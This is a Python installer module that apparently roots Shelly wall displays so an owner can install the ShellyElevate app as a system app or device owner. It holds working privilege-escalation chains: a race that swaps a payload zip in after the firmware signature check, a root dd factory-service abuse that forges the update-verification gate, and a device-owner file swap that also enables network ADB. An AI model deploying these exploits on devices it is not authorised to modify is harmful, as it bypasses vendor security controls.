"""System install: ShellyElevate as a system app or the device owner, so it does not fight for the screen.

A plain 'pm install' leaves the stock Shelly app in charge after a boot: on newer models it is the
device owner and may keep ShellyElevate out. The system install, the same as tools/install.py of
the app repository, avoids that:

gen1  older models (Android 7, userdebug builds) allow 'adb root'. The app goes into
      /system/priv-app (a system app the stock app does not stop) and the stock app is disabled.
gen2  newer models (Android 11 user builds) refuse 'adb root'. Root comes from the stock firmware
      update path: the stock update script verifies a genuine signed Shelly firmware zip, and a
      watcher swaps our payload in right after the check. The payload, sourced by the stock script
      as root, installs the app and can make it the device owner, which takes that role from the
      stock app. Nothing here changes the home app.

Pure functions without Home Assistant imports, like steps. Keep the payload in sync with
tools/install.py of the app.
"""

from __future__ import annotations

import base64
from dataclasses import dataclass
import io
import json
import re
from typing import Any, Literal
import zipfile

from .steps import ADB_PORT, APP_PACKAGE, INIT_RC, PRIV_APP_DIR, STOCK_PACKAGE, adb_key_command, parse_baseline

PRIV_APK = f"{PRIV_APP_DIR}/ShellyElevateV2.apk"
TMP = "/data/local/tmp"
PAYLOAD_APK = f"{TMP}/ShellyElevateV2.apk"
PAYLOAD_ZIP = f"{TMP}/payload.zip"
OFFICIAL_ZIP = f"{TMP}/official.zip"
WATCHER_SH = f"{TMP}/watcher.sh"
WATCHER_OUT = f"{TMP}/watcher.out"
PAYLOAD_LOG = f"{TMP}/se_payload.log"
SWAP_LOG = f"{TMP}/se_swap.log"
ARMED_LOG = f"{TMP}/se_armed.log"
STOCK_UPDATE_SCRIPT = "/system/bin/check_stargate_update.sh"
ADMIN = f"{APP_PACKAGE}/.ShellyDeviceAdminReceiver"
RECEIVER_CLASS = b"ShellyDeviceAdminReceiver"
FW_NAME = "WallDisplayV2"
"""The stock script refuses a manifest whose name is not this."""
LOG_TAG = "ShellyWallDisplay"
ADMIN_FULL = f"{APP_PACKAGE}/{APP_PACKAGE}.ShellyDeviceAdminReceiver"
"""the admin component in full form like android writes it into the owner files"""
OWNER_FILE = "/data/system/device_owner_2.xml"
SWAP_FILES = (OWNER_FILE, "/data/system/device_admins.xml")
"""the files the owner swap patches and locks. the owner file is required"""
POLICY_FILE = "/data/system/device_policies.xml"
"""android 11 keeps the active admins of user 0 here. the swap never touches it"""
OWNER_FILES = (*SWAP_FILES, POLICY_FILE, "/data/system/users/0/device_policies.xml")
"""everything an older run may have locked. the restore unlocks all of them"""

# the new primary gen2 delivery (verified local-root forge). the rockchip flash_img factory service
# and the properties it reads, plus the paths the stock updater path reads. details and the HARDWARE
# VERIFIED status are at the "gen2 primary" section further down.
FLASH_IMG_SH = "/vendor/bin/flash_img.sh"
FLASH_IMG_RC = "/vendor/etc/init/hw/init.rk30board.rc"
FLASH_IF_PROP = "vendor.flash_if_path"
FLASH_OF_PROP = "vendor.flash_of_path"
UPDATE_ARRIVED_PROP = "cloud.shelly.update_arrived"
MALI_DEV = "/dev/mali0"
"""the mali bifrost gpu char device the page cache root needs, readable and writable by the shell user."""
MALI_HELPER_NAME = "se_mali_root"
"""the stripped arm64 helper bundled next to this module (the same binary as tools/se_mali_root)."""
OTA_UPDATE_ZIP = "/data/ota_package/update.zip"
"""system:cache 0770 so shell cannot write it: PRIMITIVE 1 (root dd) puts the payload zip there.
the fixed path fits both the 2.8.x fixed SRC_ZIP script and the 2.6.0 realpath $1 script."""
VERIFIED_FILE = "/cache/.update_verified"
"""the whole-file gate waits for this and requires it to equal "1"; the forge writes "1" to it."""
FORGE_ONE = f"{TMP}/se_one"
FORGE_SELFTEST_SRC = f"{TMP}/se_probe_src"
FORGE_SELFTEST_DST = f"{TMP}/se_probe_dst"
FORGE_SH = f"{TMP}/se_forge.sh"
FORGE_OUT = f"{TMP}/se_forge.out"
FORGE_ITERATIONS = 12
"""the stock script waits a few seconds for /cache/.update_verified; forge it about once a second."""

Method = Literal["gen1", "gen2"]

_STOCK_LINE = "'^package:" + STOCK_PACKAGE.replace(".", "\\.") + "$'"

ROUTE_CHECK = (
    "echo sdk=$(getprop ro.build.version.sdk);"
    " echo debuggable=$(getprop ro.debuggable);"
    " echo shell_uid=$(id -u);"
    f" echo gen2_script=$(ls {STOCK_UPDATE_SCRIPT} 2>/dev/null);"
    f" echo stock=$(pm path {STOCK_PACKAGE} | head -n 1);"
    f" echo stock_disabled=$(pm list packages -d {STOCK_PACKAGE} | grep -c {_STOCK_LINE});"
    f" echo stock_version=$(dumpsys package {STOCK_PACKAGE} | grep -m 1 -oE 'versionName=[^ ]+' | cut -d= -f2);"
    " echo display_id=$(getprop ro.build.display.id);"
    " echo incremental=$(getprop ro.build.version.incremental);"
    f" echo app=$(pm path {APP_PACKAGE} | head -n 1);"
    f" echo priv_app=$(ls -d {PRIV_APP_DIR} 2>/dev/null);"
    f" echo owner=$(dumpsys device_policy 2>/dev/null | grep -A 3 'Device Owner' | grep -c '{{{APP_PACKAGE}/');"
    " echo selinux=$(getenforce 2>/dev/null);"
    f" echo mali=$([ -c {MALI_DEV} ] && [ -r {MALI_DEV} ] && [ -w {MALI_DEV} ] && echo 1);"
    f" echo flash_img=$(ls {FLASH_IMG_SH} 2>/dev/null);"
    f" echo flash_img_if=$(grep -c {FLASH_IF_PROP} {FLASH_IMG_SH} 2>/dev/null);"
    f" echo flash_img_service=$(grep -c 'service flash_img' {FLASH_IMG_RC} 2>/dev/null);"
    " echo home=$(cmd package resolve-activity --brief -a android.intent.action.MAIN"
    " -c android.intent.category.HOME 2>/dev/null | tail -n 1)"
)
"""Read-only: which system install this display takes and what is on it already."""


@dataclass(frozen=True, slots=True)
class Route:
    """What ROUTE_CHECK found."""

    sdk: int | None
    debuggable: bool
    """'adb root' is allowed (older models)."""
    shell_root: bool
    """adbd already runs as root."""
    gen2_script: bool
    """The stock firmware update script of the newer models is there."""
    stock_installed: bool
    stock_enabled: bool
    stock_version: str | None
    build_id_hint: str | None
    """Shelly build id as the build props report it (20260512-133707/2.6.0-0c778f4b), if they do."""
    incremental: str | None
    """ro.build.version.incremental (install.py uses it when no prop has the build id shape)."""
    app_installed: bool
    priv_app: bool
    """A copy of the app is in /system/priv-app."""
    device_owner: bool
    """ShellyElevate is the device owner."""
    home: str | None = None
    """The default home activity (package/activity), None when Android would ask."""
    selinux_permissive: bool = False
    """getenforce is Permissive, so a denied shell setprop/ctl.start is logged but allowed."""
    flash_img: bool = False
    """the rockchip flash_img factory service is there (PRIMITIVE 1, a root dd driven from shell)."""
    mali_dev: bool = False
    """/dev/mali0 is there and the shell user can read and write it (the gpu page cache root needs it)."""

    @property
    def forge(self) -> bool:
        """The read-only preconditions for the new primary gen2 delivery hold.

        a dd self-test at install still confirms the primitive actually lands (safe on models not
        tested yet, like the XL): see SystemInstaller._probe_forge.
        """
        return self.method == "gen2" and self.selinux_permissive and self.flash_img

    @property
    def mali(self) -> bool:
        """The read-only preconditions for the gpu page cache root hold (the new primary gen2 path).

        it needs no firmware zip and no stock verifier race and works where the forge signature gate is
        patched for real (2.8.7). the helper binary being bundled is checked by the installer, and the
        exploit is not probed because it cannot run without rooting, so this stays a read-only gate.
        """
        return self.method == "gen2" and self.selinux_permissive and self.gen2_script and self.mali_dev

    @property
    def other_home(self) -> bool:
        """Another app than the stock one is the home app (Ultra Small Launcher for example)."""
        home = self.home or ""
        return "/" in home and not home.startswith(f"{STOCK_PACKAGE}/") and "ResolverActivity" not in home

    @property
    def method(self) -> Method | None:
        """The system install this display can take, None when neither works."""
        if self.debuggable or self.shell_root:
            return "gen1"
        if self.gen2_script and self.stock_installed and self.stock_enabled:
            return "gen2"
        return None

    def as_dict(self) -> dict[str, Any]:
        """For the panel."""
        return {
            "sdk": self.sdk,
            "method": self.method,
            "gen2_script": self.gen2_script,
            "stock_version": self.stock_version,
            "stock_installed": self.stock_installed,
            "stock_enabled": self.stock_enabled,
            "app_installed": self.app_installed,
            "priv_app": self.priv_app,
            "device_owner": self.device_owner,
            "forge": self.forge,
            "mali": self.mali,
            "selinux_permissive": self.selinux_permissive,
            "flash_img": self.flash_img,
            "mali_dev": self.mali_dev,
        }


def parse_route(output: str) -> Route:
    """Parse the ROUTE_CHECK output."""
    values = parse_baseline(output)
    sdk = values.get("sdk", "")
    build_id = next((v for v in (values.get("display_id"), values.get("incremental")) if v and "/" in v), None)
    owner = values.get("owner", "0")
    return Route(
        sdk=int(sdk) if sdk.isdigit() else None,
        debuggable=values.get("debuggable") == "1",
        shell_root=values.get("shell_uid") == "0",
        gen2_script=bool(values.get("gen2_script")),
        stock_installed=values.get("stock", "").startswith("package:"),
        stock_enabled=values.get("stock_disabled", "0") == "0",
        stock_version=values.get("stock_version") or None,
        build_id_hint=build_id,
        incremental=values.get("incremental") or None,
        app_installed=values.get("app", "").startswith("package:"),
        priv_app=bool(values.get("priv_app")) or values.get("app", "").startswith("package:/system/"),
        device_owner=owner.isdigit() and int(owner) > 0,
        home=values.get("home") or None,
        selinux_permissive=values.get("selinux", "").strip().lower() == "permissive",
        flash_img=(
            bool(values.get("flash_img"))
            and values.get("flash_img_if", "0") not in ("0", "")
            and values.get("flash_img_service", "0") not in ("0", "")
        ),
        mali_dev=values.get("mali") == "1",
    )


# ------------------------------------------------------------------------------------------ gen1

GEN1_REMOUNT_RW = "mount -o rw,remount /system 2>/dev/null || mount -o rw,remount /"
GEN1_REMOUNT_RO = "mount -o ro,remount /system 2>/dev/null || mount -o ro,remount /"

GEN1_PREPARE = (
    f"{GEN1_REMOUNT_RW}; mkdir -p {PRIV_APP_DIR} && touch {PRIV_APP_DIR}/.rw && rm {PRIV_APP_DIR}/.rw"
    " && echo ready || echo 'Error: /system is not writable even as root'"
)
"""Runs as root (adb root) before the APK is pushed to PRIV_APK."""

GEN1_UNDO_PUSH = f"rm -rf {PRIV_APP_DIR}; {GEN1_REMOUNT_RO}; true"
"""After a failed push: no half written app in /system."""

_INIT_RC_BODY = "on property:sys.boot_completed=1\\n" + "".join(
    f"    chmod 0664 /dev/input/event{n}\\n" for n in range(16)
)


def gen1_finish_commands(adb_public_key: str | None = None) -> list[tuple[str, str]]:
    """After the push: label the APK, let the app read the touchscreen behind other apps, /system read-only again.

    with a key it is also trusted for good so no prompt waits on the screen after the reboot
    """
    commands = [
        (
            "priv_app",
            f"chmod 644 {PRIV_APK} && chcon u:object_r:system_file:s0 {PRIV_APK} && echo labelled"
            " || echo 'Error: the app in /system could not be labelled'",
        ),
        (
            "init_rc",
            f"mkdir -p /system/etc/init && printf '{_INIT_RC_BODY}' > {INIT_RC}"
            f" && chmod 644 {INIT_RC} && chcon u:object_r:system_file:s0 {INIT_RC}; true",
        ),
        ("remount_ro", f"{GEN1_REMOUNT_RO}; true"),
        # as root, so Home Assistant still reaches the display over the network after the reboot
        (
            "adb_tcp_persist",
            f"setprop persist.adb.tcp.port {ADB_PORT}; settings put global adb_enabled 1; true",
        ),
    ]
    if adb_public_key:
        # adbd runs as root here so no su is needed
        commands.append(("adb_key_root", adb_key_command(adb_public_key)))
    return commands


# ------------------------------------------------------------------------------------------ gen2

# The stock updater SOURCES this file as root (. ./updater-script), so it must not call exit and must
# not leave the parent shell redirected; the brace group keeps the redirect local. init runs the
# updater with a tight umask, so open it up first or adb cannot read the log.
PAYLOAD_HEAD = r"""#!/system/bin/sh
# ShellyElevate gen2 root payload, sourced as root by check_stargate_update.sh (issues #85 #117)
se_umask=$(umask)
umask 022
{
  echo "payload uid: $(id)"
  se_pkg=PKGNAME
  se_admin=ADMINCOMP
"""

PAYLOAD_TAIL = r"""
  sync
  echo "payload done"
} >TMPDIR/se_payload.log 2>&1
umask $se_umask
VERSIONLINE
true
"""

PAYLOAD_INSTALL = r"""
  echo "installing app"
  pm install -r -g -d "TMPDIR/ShellyElevateV2.apk" || pm install -r "TMPDIR/ShellyElevateV2.apk"
  se_rc=$?
  echo "pm install rc=$se_rc"

  settings put global development_settings_enabled 1
  settings put global adb_enabled 1
  settings put global adb_wifi_enabled 1
  setprop persist.adb.tcp.port PORTNUM
ADBKEYLINE"""

# makes ShellyElevate the device owner by cloning the stock owner files and swapping the identity
# android 11 reads the owner from device_owner_2.xml only. stargate.rc copies it and device_admins.xml
# from /system on every boot so both get our component in full form and are locked
# device_admins.xml is a leftover android 11 does not read so a failure there does not block
# device_policies.xml belongs to android and is never touched
# all or nothing for the owner file: patched into a copy and checked then backed up and the lock tested
# before anything is replaced. a failure while replacing or locking it puts every stock copy back
# after the swap dpm makes the app an active admin. stock runs its owner without one so that only warns
# only runs when pm install worked and the installed app has the admin receiver
# se_ prefixed variables since the stock script shares the shell
PAYLOAD_OWNER = r"""
  se_names_stock() { grep -q -e "STOCKPKG/" -e "package=\"STOCKPKG\"" "$1"; }
  se_rollback() {
    for se_f in SWAPFILES; do
      [ -f "$se_f.sestock" ] || continue
      chattr -i "$se_f" 2>/dev/null
      if cp -p "$se_f.sestock" "$se_f.senew" && chown system:system "$se_f.senew" && chmod 0600 "$se_f.senew" \
          && mv -f "$se_f.senew" "$se_f"; then
        restorecon "$se_f" 2>/dev/null
        echo "rolled back $se_f"
      else
        echo "warn: could not roll back $se_f"
      fi
    done
  }
  if [ "$se_rc" != 0 ]; then
    echo "warn: pm install failed, device owner files left alone"
    echo "device owner files ready: 0"
  elif ! dumpsys package "$se_pkg" 2>/dev/null | grep -q "ShellyDeviceAdminReceiver"; then
    echo "warn: the installed app has no ShellyDeviceAdminReceiver, device owner files left alone"
    echo "device owner files ready: 0"
  else
    se_full=ADMINFULL
    se_ready=""
    se_made=""
    se_owner=0
    se_fail=0
    se_touched=0
    for se_f in SWAPFILES; do
      [ -f "$se_f" ] || continue
      if grep -q "PKGNAME/" "$se_f" && ! se_names_stock "$se_f"; then
        echo "$se_f already names $se_pkg"
        [ "$se_f" = OWNERFILE ] && se_owner=1
        continue
      fi
      se_names_stock "$se_f" || continue
      rm -f "$se_f.senew"
      # the component in full form like android writes it then package=
      sed -e "s#STOCKRE/[^\"]*#$se_full#g" -e "s#package=\"STOCKRE\"#package=\"$se_pkg\"#g" "$se_f" > "$se_f.senew"
      if [ -s "$se_f.senew" ] && ! se_names_stock "$se_f.senew" && grep -q "\"$se_full\"" "$se_f.senew" \
          && [ "$(wc -l < "$se_f")" = "$(wc -l < "$se_f.senew")" ]; then
        se_ready="$se_ready $se_f"
        [ "$se_f" = OWNERFILE ] && se_owner=1
      elif [ "$se_f" = OWNERFILE ]; then
        echo "warn: $se_f did not patch cleanly"
        se_fail=1
      else
        echo "warn: $se_f did not patch cleanly, left as it is"
        rm -f "$se_f.senew"
      fi
    done
    [ $se_owner = 1 ] || se_fail=1
    # keep the first stock copy of every file for the restore. no backup of the owner file means no swap
    if [ $se_fail = 0 ]; then
      se_keep=""
      for se_f in $se_ready; do
        if [ -f "$se_f.sestock" ]; then
          se_keep="$se_keep $se_f"
        elif cp -p "$se_f" "$se_f.sestock"; then
          se_keep="$se_keep $se_f"
          se_made="$se_made $se_f"
        elif [ "$se_f" = OWNERFILE ]; then
          echo "warn: could not back up $se_f"
          rm -f "$se_f.sestock"
          se_fail=1
        else
          echo "warn: could not back up $se_f, left as it is"
          rm -f "$se_f.sestock" "$se_f.senew"
        fi
      done
      se_ready=$se_keep
    fi
    # without a working lock the boot copy would bring back the stock owner so prove it first
    if [ $se_fail = 0 ]; then
      se_t=/data/system/.se_locktest
      rm -f "$se_t"
      echo test > "$se_t" && chattr +i "$se_t" 2>/dev/null
      case "$(lsattr "$se_t" 2>/dev/null | cut -d' ' -f1)" in
        *i*) ;;
        *) echo "warn: chattr +i does not work on /data/system"; se_fail=1 ;;
      esac
      chattr -i "$se_t" 2>/dev/null
      rm -f "$se_t"
    fi
    if [ $se_fail = 0 ]; then
      for se_f in $se_ready; do
        chattr -i "$se_f" 2>/dev/null
        se_touched=1
        if chown system:system "$se_f.senew" && chmod 0600 "$se_f.senew" && mv -f "$se_f.senew" "$se_f"; then
          restorecon "$se_f" 2>/dev/null
          echo "patched $se_f"
        elif [ "$se_f" = OWNERFILE ]; then
          echo "warn: could not replace $se_f"
          se_fail=1
          break
        else
          echo "warn: could not replace $se_f, left as it is"
        fi
      done
    fi
    # lock every swap file that names us including the ones a former run already patched
    if [ $se_fail = 0 ]; then
      for se_f in SWAPFILES; do
        [ -f "$se_f" ] && grep -q "PKGNAME/" "$se_f" || continue
        chattr +i "$se_f" 2>/dev/null
        case "$(lsattr "$se_f" 2>/dev/null | cut -d' ' -f1)" in
          *i*) echo "locked $se_f" ;;
          *)
            if [ "$se_f" = OWNERFILE ]; then
              echo "warn: could not lock $se_f"
              se_fail=1
              break
            fi
            echo "warn: could not lock $se_f, the boot copy puts the stock one back" ;;
        esac
      done
    fi
    for se_f in SWAPFILES; do rm -f "$se_f.senew"; done
    if [ $se_fail = 0 ]; then
      # android records the active admin itself. dpm can exit 0 on an error so read its output
      se_out=$(dpm set-active-admin --user 0 "$se_admin" 2>&1)
      echo "$se_out"
      case "$se_out" in
        *Success*) echo "active admin set" ;;
        *) echo "warn: dpm set-active-admin failed, the owner works without it like on stock" ;;
      esac
      echo "device owner files ready: 1"
    else
      echo "warn: owner file ok=$se_owner, the swap needs it and no failure"
      # anything already replaced goes back so the display never boots with a mixed owner
      if [ $se_touched = 1 ]; then
        se_rollback
      else
        for se_f in $se_made; do rm -f "$se_f.sestock"; done
      fi
      echo "device owner files ready: 0"
    fi
  fi
"""

# unlocks the owner files and puts the saved stock copies back. the stock boot copy restores the rest
# then drops the active admin record of the app from device_policies.xml so pm uninstall works again
PAYLOAD_RESTORE = r"""
  # unlocks every file an older run may have locked and puts the saved stock copies back
  for se_f in OWNERFILES; do
    [ -f "$se_f" ] || [ -f "$se_f.sestock" ] || continue
    chattr -i "$se_f" 2>/dev/null
    if [ -f "$se_f.sestock" ]; then
      cp "$se_f.sestock" "$se_f.senew" && chown system:system "$se_f.senew" && chmod 0600 "$se_f.senew" \
        && mv -f "$se_f.senew" "$se_f" && rm -f "$se_f.sestock" && echo "restored $se_f"
      restorecon "$se_f" 2>/dev/null
    else
      echo "unlocked $se_f"
    fi
  done
  # dpm cannot remove a non test admin and pm uninstall then fails so drop our admin record here
  se_p=POLICYFILE
  se_name="PKGRE/[^\"]*ShellyDeviceAdminReceiver\""
  se_sedname="<admin name=\"PKGRE\/[^\"]*ShellyDeviceAdminReceiver\""
  if [ -f "$se_p" ] && grep -q "<admin name=\"$se_name" "$se_p"; then
    rm -f "$se_p.senew"
    if cp -p "$se_p" "$se_p.sebak" \
        && sed -e "/$se_sedname[^>]*\/>/d" -e "/$se_sedname/,/<\/admin>/d" "$se_p" > "$se_p.senew" \
        && [ -s "$se_p.senew" ] && grep -q "<policies" "$se_p.senew" && grep -q "</policies>" "$se_p.senew" \
        && [ "$(head -n 1 "$se_p")" = "$(head -n 1 "$se_p.senew")" ] \
        && [ "$(tail -n 1 "$se_p")" = "$(tail -n 1 "$se_p.senew")" ] \
        && ! grep -q "$se_name" "$se_p.senew" \
        && chown system:system "$se_p.senew" && chmod 0600 "$se_p.senew" && mv -f "$se_p.senew" "$se_p"; then
      restorecon "$se_p" 2>/dev/null
      echo "removed the active admin record of $se_pkg from $se_p"
    else
      rm -f "$se_p.senew"
      echo "warn: could not remove the active admin record of $se_pkg from $se_p, left as it is"
    fi
  else
    echo "no active admin record of $se_pkg in $se_p"
  fi
"""

# The swap only fires on a verification line after this run's arm marker: a stale line of an earlier
# attempt can never swap early, and the marker proves logcat reaches the loop.
WATCHER = """#!/system/bin/sh
armed=0
logcat -s LOGTAG | while read line; do
  case "$line" in
    *"Verification result: 1"*)
      [ $armed = 1 ] || continue
      mv TMPDIR/payload.zip TMPDIR/official.zip
      echo SWAPPED > TMPDIR/se_swap.log
      exit 0 ;;
    *"ARMMARK"*)
      armed=1
      echo ARMMARK > TMPDIR/se_armed.log ;;
  esac
done
"""

PayloadMode = Literal["install", "restore"]

PAYLOAD_INSTALLED = "pm install rc=0"
PAYLOAD_ROOT = "uid=0"
PAYLOAD_DONE = "payload done"
OWNER_READY = "device owner files ready: 1"
SWAPPED = "SWAPPED"

STOCK_SCRIPT_RUNNING = "pgrep -f 'check_stargate_update[.]sh'"
"""The brackets keep the pattern from matching the shell that carries it."""
WATCHER_RUNNING = "pgrep -f 'watcher[.]sh'"
STOP_WATCHER = f"pkill -f 'watcher[.]sh' 2>/dev/null; pkill -f 'logcat -s {LOG_TAG[:-1]}[y]' 2>/dev/null; true"
CLEAN_LOGS = f"rm -f {SWAP_LOG} {ARMED_LOG} {PAYLOAD_LOG}; true"
START_WATCHER = (
    f"chmod 755 {WATCHER_SH}; setsid /system/bin/sh -c '{WATCHER_SH}' >{WATCHER_OUT} 2>&1 </dev/null & sleep 1"
)
"""Detach the watcher so it outlives the ADB shell.

The python ADB client closes the shell stream right after the command, and a job sent to the
background inside sh -c died with it, so the watcher never armed (the adb binary hides this).
setsid gives it its own session, the outer redirects free the stream and the sleep lets it move to
init before the stream closes.
"""
READ_WATCHER_OUT = f"tail -c 300 {WATCHER_OUT} 2>/dev/null"
CLEAR_LOGCAT = "logcat -c -b all"
TRIGGER = f"setprop cloud.shelly.update_arrived {OFFICIAL_ZIP}"
READ_SWAP = f"cat {SWAP_LOG} 2>/dev/null"
READ_PAYLOAD = f"cat {PAYLOAD_LOG} 2>/dev/null"
DISARM = f"rm -f {OFFICIAL_ZIP} {PAYLOAD_ZIP}; setprop cloud.shelly.update_arrived ''"
DISARM_CHECK = f"ls {OFFICIAL_ZIP} {PAYLOAD_ZIP} 2>/dev/null; getprop cloud.shelly.update_arrived"
PAYLOAD_PRESENT = f"[ -f {PAYLOAD_ZIP} ] && echo yes || echo no"
CLEANUP = f"rm -f {WATCHER_SH} {WATCHER_OUT} {SWAP_LOG} {ARMED_LOG} {PAYLOAD_ZIP} {OFFICIAL_ZIP} {PAYLOAD_APK}; true"
STOCK_LOG = f"logcat -d -s {LOG_TAG}"
STOCK_REFUSED = re.compile(r"Refusing to install|Signature mismatch|Verification result: [^1]")
STOCK_VERIFIED = "Verification result: 1"
STOCK_HOME = (
    "cmd package query-activities --brief -a android.intent.action.MAIN -c android.intent.category.HOME"
    f" 2>/dev/null | grep -m 1 {STOCK_PACKAGE}/"
)
"""The stock app's home activity, started so the stock app runs and can verify the zip."""
STOCK_RUNNING = f"pidof {STOCK_PACKAGE}"
BOOT_COMPLETED = "getprop sys.boot_completed"
OWNER_CHECK = "dumpsys device_policy"
SET_ACTIVE_ADMIN = f"dpm set-active-admin --user 0 {ADMIN}"
"""after the reboot when android reports the owner but no active admin"""
ADMIN_REMOVE_FAILED = "could not remove the active admin record"


# -------------------------------------------- gen2 primary: verified local-root forge (no firmware)
#
# The OLD gen2 method above gets root by racing the stock updater with a logcat watcher that swaps
# our payload over a genuine signed zip after "Verification result: 1" (TOCTOU). On current firmware
# (2.8.x) the ODM check_stargate_update.sh copies the zip to a root-only dir BEFORE it verifies and
# reads a fixed path, so the swap is impossible and the install fails (issues #136 app, #16
# integration). The OLD method still works on old firmware, so it stays as the fallback (_race).
# This is the new PRIMARY path; both end in the SAME root payload above, only the delivery differs,
# and this one needs NO genuine signed firmware zip.
#
# Target: modern Rockchip (rk3326) Gen2 Wall Displays, Android 11 'user' build, no 'adb root'.
# Two read-only facts make them exploitable with local adb. HARDWARE VERIFIED on X2i (Jenna) and
# X1i (Cally) 2026-12-14, maintainer-owned, local adb only:
#   - SELinux is PERMISSIVE: a denied shell setprop/ctl.start is logged but ALLOWED.
#   - PRIMITIVE 1 (arbitrary root file copy): init.rk30board.rc defines a disabled oneshot
#     'service flash_img /vendor/bin/flash_img.sh' (user root) whose body is
#     'dd if=$(getprop vendor.flash_if_path) of=$(getprop vendor.flash_of_path)'. Both paths are
#     shell-settable props and 'setprop ctl.start flash_img' re-runs the oneshot, so shell drives a
#     root dd. To read the result back as shell, pre-create the destination shell-owned 0666: dd
#     writes the bytes without changing ownership.
#   - PRIMITIVE 2 (root command exec): 'setprop cloud.shelly.update_arrived <zip>' makes init run
#     check_stargate_update.sh as root (an init exec, NOT usermodehelper, which is dead here). It
#     sources META-INF/com/google/android/updater-script from the zip as root (uid 0, full caps) past
#     two signature gates, both bypassed: gate A (cert) passes because our zip OMITS
#     META-INF/com/android/otacert so the compared value is empty; gate B (whole-file) rm's
#     /cache/.update_verified then waits for it and requires "1" -> forge it with PRIMITIVE 1 after
#     the rm. 'pm hide cloud.shelly.stargate' first stops the real verifier writing "0" (reversible
#     with 'pm unhide', done in cleanup), so the forge is deterministic.
#
# VALIDATION: PRIMITIVE 1 (root dd) and PRIMITIVE 2 (root command exec via the forge) are
# HARDWARE-VERIFIED on X2i. The owner-swap + chattr + reboot-survival payload is REUSED unchanged
# from the old method (build_payload / payload_script) and was NOT re-verified through this delivery
# path: it still needs a hardware test. On the XL (Blake) the same ODM updater shows in its logs
# (#136/#130) so PRIMITIVE 2 almost certainly works; PRIMITIVE 1 is the only unknown, hence the
# probe + fallback to _race keeps it safe there.


def flash_dd_command(src: str, dst: str) -> str:
    """PRIMITIVE 1: copy src to dst as root through the rockchip flash_img factory service.

    setprop is allowed (permissive) and 'setprop ctl.start flash_img' re-runs the disabled oneshot,
    whose dd runs as root. the caller waits for the copy to land (it is asynchronous).
    """
    return f"setprop {FLASH_IF_PROP} {src}; setprop {FLASH_OF_PROP} {dst}; setprop ctl.start flash_img"


FORGE_CLEAR_PROPS = f"setprop {FLASH_IF_PROP} ''; setprop {FLASH_OF_PROP} ''"


def forge_selftest_setup(token: str) -> str:
    """Write a known token to a shell file, pre-create a shell-owned 0666 destination, then root-dd.

    dd keeps the destination's shell ownership (it only writes the bytes), so shell reads the result
    back: PRIMITIVE 1 is proven without changing anything on the display for good (a quick self-test).
    """
    return (
        f"printf %s {token} > {FORGE_SELFTEST_SRC}; : > {FORGE_SELFTEST_DST}; chmod 666 {FORGE_SELFTEST_DST}; "
        + flash_dd_command(FORGE_SELFTEST_SRC, FORGE_SELFTEST_DST)
    )


FORGE_SELFTEST_READ = f"cat {FORGE_SELFTEST_DST} 2>/dev/null"
FORGE_SELFTEST_CLEAN = f"{FORGE_CLEAR_PROPS}; rm -f {FORGE_SELFTEST_SRC} {FORGE_SELFTEST_DST}; true"

HIDE_STOCK = f"pm hide {STOCK_PACKAGE}"
"""shell can hide the stock app so its real verifier cannot write "0" and race the forge; reversible."""
UNHIDE_STOCK = f"pm unhide {STOCK_PACKAGE}"
DELIVER_PAYLOAD = flash_dd_command(PAYLOAD_ZIP, OTA_UPDATE_ZIP)
"""root-dd the pushed payload zip into the root-only ota dir the stock updater reads."""
CLEAR_ARRIVED = f"setprop {UPDATE_ARRIVED_PROP} ''"
FORGE_TRIGGER = f"setprop {UPDATE_ARRIVED_PROP} {OTA_UPDATE_ZIP}"
"""the init exec that runs check_stargate_update.sh as root (PRIMITIVE 2). cleared first so it changes."""

# the forge loop runs detached (same reason as the watcher: the python adb client closes the shell
# stream). it keeps writing "1" to /cache/.update_verified with PRIMITIVE 1 until the payload is root.
FORGE_LOOP = """#!/system/bin/sh
i=0
while [ $i -lt COUNT ]; do
  setprop FLASHIF ONEFILE
  setprop FLASHOF VERIFIED
  setprop ctl.start flash_img
  grep -q ROOTMARK PAYLOADLOG 2>/dev/null && break
  sleep 1
  i=$((i + 1))
done
"""


def forge_loop_script() -> bytes:
    """The detached loop that forges the whole-file gate until the payload runs as root."""
    return (
        FORGE_LOOP.replace("COUNT", str(FORGE_ITERATIONS))
        .replace("FLASHIF", FLASH_IF_PROP)
        .replace("FLASHOF", FLASH_OF_PROP)
        .replace("ONEFILE", FORGE_ONE)
        .replace("VERIFIED", VERIFIED_FILE)
        .replace("ROOTMARK", PAYLOAD_ROOT)
        .replace("PAYLOADLOG", PAYLOAD_LOG)
    ).encode()


START_FORGE = (
    f"printf 1 > {FORGE_ONE}; chmod 755 {FORGE_SH};"
    f" setsid /system/bin/sh -c '{FORGE_SH}' >{FORGE_OUT} 2>&1 </dev/null & sleep 1"
)
"""detach the forge loop so it outlives the adb shell (see START_WATCHER for why)."""
STOP_FORGE = "pkill -f 'se_forge[.]sh' 2>/dev/null; true"
FORGE_RUNNING = "pgrep -f 'se_forge[.]sh'"
FORGE_DISARM = f"{STOP_FORGE}; {CLEAR_ARRIVED}; {FORGE_CLEAR_PROPS}; {UNHIDE_STOCK}; true"
"""undo everything before the payload runs as root: stop the loop, clear the trigger and props, unhide."""
FORGE_DISARM_CHECK = f"getprop {UPDATE_ARRIVED_PROP}; getprop {FLASH_IF_PROP}; getprop {FLASH_OF_PROP}"
"""empty when the trigger and both props are cleared (the display is clean again)."""
FORGE_CLEANUP = (
    f"{STOP_FORGE}; {CLEAR_ARRIVED}; {FORGE_CLEAR_PROPS}; {UNHIDE_STOCK};"
    f" rm -f {FORGE_SH} {FORGE_OUT} {FORGE_ONE} {FORGE_SELFTEST_SRC} {FORGE_SELFTEST_DST}"
    f" {PAYLOAD_ZIP} {PAYLOAD_APK}; true"
)
"""on the way out: unhide the stock app and remove our temp files (the stock script removes the
root-only update.zip and /cache/.update_verified itself)."""


def arm_command(marker: str) -> str:
    """Writes the arm marker to the log the watcher reads, then shows whether it saw it."""
    return f"log -p E -t {LOG_TAG} {marker}; cat {ARMED_LOG} 2>/dev/null"


def watcher_script(marker: str) -> bytes:
    """The watcher, armed by marker."""
    return WATCHER.replace("TMPDIR", TMP).replace("LOGTAG", LOG_TAG).replace("ARMMARK", marker).encode()


def read_zip_manifest(data: bytes | str) -> str | None:
    """manifest.json of a firmware zip (bytes or a file path) as a raw string, None when it has none."""
    try:
        with zipfile.ZipFile(io.BytesIO(data) if isinstance(data, bytes) else data) as zf:
            for name in ("manifest.json", "META-INF/manifest.json"):
                if name in zf.namelist():
                    return zf.read(name).decode("utf-8", "replace").strip()
    except (OSError, zipfile.BadZipFile):
        pass
    return None


